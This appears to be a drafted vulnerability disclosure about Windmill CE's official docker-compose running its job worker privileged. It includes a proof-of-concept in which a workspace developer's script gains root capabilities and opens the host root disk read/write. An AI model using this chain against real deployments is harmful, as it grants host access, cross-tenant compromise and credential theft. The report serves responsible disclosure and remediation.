# Windmill CE: Official `docker-compose.yml` Runs the Job Worker with `privileged: true` — Any Workspace Member Obtains Read/Write Access to the Host Root Filesystem

## 1. Submission Details

| Item                | Value                                                        |
| ------------------- | ------------------------------------------------------------ |
| Product             | Windmill (windmill-labs/windmill), Community Edition (CE)     |
| Affected version    | v1.880.1 (reproduction); the `windmill_worker` service in `docker-compose.yml` on `master` still sets `privileged: true` as of 2026-12-24 (line 87) |
| Affected endpoint   | `POST /api/w/{workspace}/scripts/create` then `POST /api/w/{workspace}/jobs/run/p/{path}` |
| Vulnerability class | CWE-250 Execution with Unnecessary Privileges / CWE-269 Improper Privilege Management / CWE-668 Exposure of Resource to Wrong Sphere |
| Preconditions       | Deployment from the repository's own `docker-compose.yml`; attacker is an ordinary workspace member (`developer`, `super_admin=false`) with permission to create and run scripts |
| CVSS 3.1            | `9.9` `AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H` (`8.8` if scope is scored unchanged) |
| Test environment    | Ubuntu + Docker Compose; `postgres:18` (default password `changeme`); port 8000 exposed, no WAF/reverse proxy; host root partition `/dev/sda2` (ext4, 79 GB) |
| Verified on         | 2026-11-21 (reproduction); `docker-compose.yml` re-checked 2026-12-24     |

## 2. Product Overview

Windmill is an open-source developer platform for internal code (APIs, background jobs, workflows, UIs), widely self-hosted via the official Docker Compose or Helm charts. Workspaces have roles (operator, developer, admin, super-admin); any developer can create and run scripts and flows, which are executed by `windmill_worker` containers.

## 3. Vulnerability Description

The `windmill_worker` service in the repository's own `docker-compose.yml` is started with `privileged: true` (lines 74-94; the comment explains it is meant to enable the `--mount-proc` PID-namespace flag):

```yaml
# docker-compose.yml (master, 2026-12-24)
  windmill_worker:
    image: ${WM_IMAGE}
    ...
    # Uncomment to enable PID namespace isolation (recommended for security)
    # Requires privileged mode for --mount-proc flag
    # See: https://www.windmill.dev/docs/advanced/security_isolation
    privileged: true
    environment:
      - DATABASE_URL=${DATABASE_URL}
      - MODE=worker
      - WORKER_GROUP=default
      - FAVOR_UNSHARE_PID=true
```

A privileged container is not confined by Docker's default capability set, device cgroup, seccomp or AppArmor profiles. Job commands are launched through `build_command_with_isolation()` (`backend/windmill-worker/src/common.rs`, reported at line 1089 in v1.880.1) using `unshare --user --map-root-user --pid --fork --mount-proc`, so the task process runs as `uid=0` inside the container with **all 41 capabilities** (`CapEff: 000001ffffffffff`) and can see the host block devices `/dev/sda*`.

`nsjail` sandboxing is off by default (`DISABLE_NSJAIL` defaults to `true`, `backend/windmill-worker/src/worker.rs`; the repository's own `backend/THREAT_MODEL.md` cites `worker.rs:346`). When unshare is unavailable, the worker continues executing anyway (fail-open, `common.rs` ~line 1118 in v1.880.1), and the isolation status is only printed, not enforced (`worker.rs:5324-5330`).

The result is that an ordinary workspace member's script can open the host root partition read/write:

```bash
id
grep CapEff /proc/self/status
ls -l /dev/sd*
python3 -c "import os; fd=os.open('/dev/sda2', os.O_RDWR); d=os.pread(fd,2048,0); print('host_disk_fd=',fd); print('ext4_magic=', d[1080:1082].hex()); os.close(fd)"
```

Observed output: `uid=0(root)`, `CapEff: 000001ffffffffff`, `/dev/sda`, `/dev/sda1`, `/dev/sda2`, `host_disk_fd= 3`, `ext4_magic= 53ef`.

## 4. Reproduction (Developer member → host root disk)

1. Log in as an ordinary member and confirm the role:

```http
POST /api/auth/login HTTP/1.1
Host: TARGET:8000
Content-Type: application/json

{"email":"tenant3@example.com","password":"tenant3pass"}
```

```http
GET /api/users/whoami HTTP/1.1
Authorization: Bearer <JWT>
```

The response shows `super_admin=false`.

2. Create a bash script in the victim workspace:

```http
POST /api/w/victim/scripts/create HTTP/1.1
Authorization: Bearer <JWT>
Content-Type: application/json

{"path":"u/tenant3/poc_<ts>","language":"bash","summary":"worker privilege poc","content":"<payload above>"}
```

3. Run it and read the logs:

```http
POST /api/w/victim/jobs/run/p/u/tenant3/poc_<ts> HTTP/1.1
Authorization: Bearer <JWT>
Content-Type: application/json

{"args":{}}
```

```http
GET /api/w/victim/jobs_u/get/{job}
GET /api/w/victim/jobs_u/get_logs/{job}
```

4. Expected log output:

```text
uid=0(root) gid=0(root) groups=0(root)
CapEff:	000001ffffffffff
crw------- 1 root root ... /dev/sda
brw-rw---- 1 root disk ... /dev/sda1
brw-rw---- 1 root disk ... /dev/sda2
host_disk_fd= 3
ext4_magic= 53ef
```

5. Host-side confirmation that the device is the host root filesystem:

```console
$ findmnt -no SOURCE,FSTYPE,TARGET /
/dev/sda2 ext4 /
$ docker inspect windmill-lab-windmill_worker-1 --format '{{.HostConfig.Privileged}}'
true
```

The PoC only opens `/dev/sda2` with `O_RDWR` and reads the superblock; no data is written.

![screenshot 1](./Windmill-privileged-worker.assets/screenshot-1.png)

![screenshot 2](./Windmill-privileged-worker.assets/screenshot-2.png)

## 5. Impact

1. **Host root filesystem read/write from a low-privilege workspace member**: an attacker can read `/etc/shadow`, SSH private keys, host configuration, and other containers' data, and can modify the host filesystem for persistence.
2. **Cross-tenant compromise**: one tenant's developer can affect every workload on the same Docker host, not only their own workspace.
3. **Credential exposure**: the worker holds `DATABASE_URL` and workspace secrets; host-level access also exposes the database (`postgres:18`, default password `changeme`) and other services on the host network.

## 6. Remediation

1. Remove `privileged: true` from the shipped `docker-compose.yml` (line 87) and run the worker with minimal privileges:
   `cap_drop: [ALL]`, `security_opt: ["no-new-privileges:true"]`, `read_only: true`, no `devices`.
   Use nsjail (`DISABLE_NSJAIL=false`) or gVisor/Kata for PID isolation instead of privileged + unshare.
2. In `backend/windmill-worker/src/common.rs`, explicitly clear `CapBnd`/`CapEff` (capset) and set `no_new_privs` before launching job commands; run jobs as a non-root user.
3. Make isolation initialization fail-closed (`common.rs` ~line 1118): refuse to run jobs when the namespace/sandbox cannot be established.
4. Make the isolation status reported by `worker.rs:5324-5330` reflect the actually effective state (probe at execution time), not the configured intent.
5. Separate networks for worker and database/control plane; do not ship the default `changeme` database password.

## 7. References

- CWE-250 / CWE-269 / CWE-668
- Windmill source: <https://github.com/windmill-labs/windmill> (`docker-compose.yml`, `backend/windmill-worker/src/common.rs`, `backend/windmill-worker/src/worker.rs`)
- Vendor isolation documentation: <https://www.windmill.dev/docs/advanced/security_isolation>
- Vendor threat model: `backend/THREAT_MODEL.md` (T5 "Worker compromise & cross-tenant access via weak-by-default isolation"; EP15 lists "privileged containers" in docker-compose defaults; recommends removing privileged/dind defaults from the shipped compose)
- Prior public discussion: issue #7619 (2026-01-20, "Fix intentional security vulnerability in Community Edition"); PR #12288 (2026-11-06, isolation probe log levels)
- Related CVE: CVE-2026-47107 (nsjail `/etc` bind mount, < 1.703.2) — a different issue

---

> Notes before submission:
>
> 1. **Novelty risk is high.** Windmill's own `backend/THREAT_MODEL.md` already documents T5 ("weak-by-default isolation", status *unmitigated*) and lists `privileged containers` among the docker-compose defaults in EP15, and issue #7619 (2026-01-20) publicly discussed the Community Edition having no sandboxing. The concrete `privileged: true` worker → host `/dev/sda2` read/write chain appears not to have a dedicated public report or CVE, but a reviewer may treat it as a documented, accepted deployment risk. Frame it as "official compose default grants host disk access to any workspace member" rather than a novel sandbox escape.
> 2. As of 2026-12-24 no CVE exists for the `privileged: true` worker; the closest CVE (CVE-2026-47107) concerns nsjail `/etc` bind mounts on older versions.
> 3. `TARGET`, workspace names, test accounts and host device paths are placeholders; redact real values in any screenshots used in the submission.
